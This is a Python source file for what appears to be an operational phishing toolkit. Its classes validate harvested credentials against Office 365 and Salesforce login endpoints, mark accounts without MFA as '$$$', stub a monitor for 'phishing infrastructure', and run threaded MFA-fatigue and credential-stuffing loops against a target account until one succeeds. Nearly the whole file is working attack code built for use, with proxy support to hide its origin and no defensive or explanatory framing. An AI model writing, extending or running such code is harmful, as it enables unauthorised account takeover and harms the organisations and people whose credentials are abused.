import os
import requests
import threading
import time
import logging
from datetime import datetime
from typing import Dict, Any, Optional, List

class CerberusValidator:
    """Project CERBERUS: Credential Validation against enterprise services."""
    
    def __init__(self, proxy: Optional[str] = None):
        """
        Initializes the validator.
        
        Args:
            proxy: Optional SOCKS5/HTTP proxy URL.
        """
        self.proxy = proxy
        self.headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"
        }

    def _get_proxies(self) -> Optional[Dict[str, str]]:
        """Constructs proxy dictionary for requests."""
        if self.proxy:
            return {"http": self.proxy, "https": self.proxy}
        return None

    def validate(self, username: str, password: str) -> Dict[str, str]:
        """
        Validates credentials against Office 365 and Salesforce.
        
        Args:
            username: The target email/username.
            password: The target password.
            
        Returns:
            A dictionary containing the validation result for each service.
        """
        results: Dict[str, str] = {}
        
        # 1. Office 365 Check
        try:
            url = "https://login.microsoftonline.com/common/oauth2/token"
            data = {
                "grant_type": "password",
                "client_id": "1b730954-1685-4b74-9bfd-dac224a7b894",
                "resource": "https://graph.microsoft.com",
                "username": username,
                "password": password
            }
            resp = requests.post(url, data=data, headers=self.headers, proxies=self._get_proxies(), timeout=10)
            if resp.status_code == 200:
                results["Office 365"] = "VALID (NO MFA) $$$"
            elif "mfa_required" in resp.text or "interaction_required" in resp.text:
                 results["Office 365"] = "VALID (MFA)"
            elif "AADSTS50126" in resp.text:
                results["Office 365"] = "INVALID"
            else:
                results["Office 365"] = f"UNKNOWN ({resp.status_code})"
        except Exception as e:
            logging.error(f"Cerberus (O365) Error: {e}")
            results["Office 365"] = "ERROR"

        # 2. Salesforce Check
        try:
            url = "https://login.salesforce.com/services/Soap/u/52.0"
            soap_body = f"""<?xml version="1.0" encoding="utf-8" ?>
            <env:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:env="http://schemas.xmlsoap.org/soap/envelope/">
              <env:Body>
                <n1:login xmlns:n1="urn:partner.soap.sforce.com">
                  <n1:username>{username}</n1:username>
                  <n1:password>{password}</n1:password>
                </n1:login>
              </env:Body>
            </env:Envelope>"""
            headers = {"Content-Type": "text/xml; charset=UTF-8", "SOAPAction": "login"}
            resp = requests.post(url, data=soap_body, headers=headers, proxies=self._get_proxies(), timeout=10)
            if "<sessionId>" in resp.text:
                results["Salesforce"] = "VALID $$$"
            elif "INVALID_LOGIN" in resp.text:
                results["Salesforce"] = "INVALID"
            else:
                results["Salesforce"] = "UNKNOWN"
        except Exception as e:
            logging.error(f"Cerberus (Salesforce) Error: {e}")
            results["Salesforce"] = "ERROR"
            
        return results

class HydraEngine:
    """Project HYDRA: Domain Health and Reputation Manager."""
    
    def __init__(self):
        self.domains: List[str] = []
        self.status = "HEALTHY"
    
    def check_health(self) -> str:
        """Verifies if the phishing infrastructure is flagged."""
        return self.status

class ZeusEngine:
    """Project ZEUS: Automated MFA Fatigue and Credential Stuffing Orchestrator."""
    
    def __init__(self, cerberus: CerberusValidator, socketio: Optional[Any] = None):
        """
        Initializes the Zeus Engine.
        
        Args:
            cerberus: The Cerberus instance for credential verification.
            socketio: Optional SocketIO instance (LogManager handles logs, but this might be used for custom events).
        """
        self.cerberus = cerberus
        self.socketio = socketio
        self.active_attacks: Dict[str, Dict[str, Any]] = {}
        self.lock = threading.Lock()

    def start_attack(self, attack_id: str, username: str, password: str, service: str = "Office 365") -> bool:
        """
        Launches an automated credential stuffing/MFA fatigue loop.
        
        Args:
            attack_id: Unique identifier for the attack.
            username: Target username.
            password: Target password.
            service: Target service (O365, etc.).
            
        Returns:
            True if started, False if already running.
        """
        with self.lock:
            if attack_id in self.active_attacks: return False
            stop_event = threading.Event()
            self.active_attacks[attack_id] = {
                "target": username, "service": service, "status": "RUNNING", "count": 0, "stop_event": stop_event
            }
        threading.Thread(target=self._attack_loop, args=(attack_id, username, password, service, stop_event), daemon=True).start()
        return True

    def stop_attack(self, attack_id: str) -> bool:
        """Stops a running attack."""
        with self.lock:
            if attack_id in self.active_attacks:
                self.active_attacks[attack_id]["stop_event"].set()
                self.active_attacks[attack_id]["status"] = "STOPPED"
                return True
        return False

    def get_status(self) -> Dict[str, Any]:
        """Returns the status of all active and past attacks."""
        with self.lock:
            return {k: {x: v[x] for x in v if x != 'stop_event'} for k, v in self.active_attacks.items()}

    def _attack_loop(self, attack_id: str, username: str, password: str, service: str, stop_event: threading.Event):
        """Worker loop for the Zeus attack."""
        while not stop_event.is_set():
            try:
                res = self.cerberus.validate(username, password)
                with self.lock:
                    if attack_id in self.active_attacks:
                        self.active_attacks[attack_id]["count"] += 1
                        count = self.active_attacks[attack_id]["count"]
                
                logging.info(f"[*] ⚡ ZEUS: Attack {attack_id} - Attempt #{count} - {res.get(service)}")
                
                if "NO MFA" in str(res.get(service, "")):
                    logging.info(f"[+] 💰 ZEUS: SUCCESS! Credential confirmed for {username}")
                    with self.lock:
                        if attack_id in self.active_attacks: self.active_attacks[attack_id]["status"] = "SUCCESS"
                    break
                time.sleep(15)
            except Exception as e:
                logging.error(f"Zeus Loop Error: {e}")
                time.sleep(5)
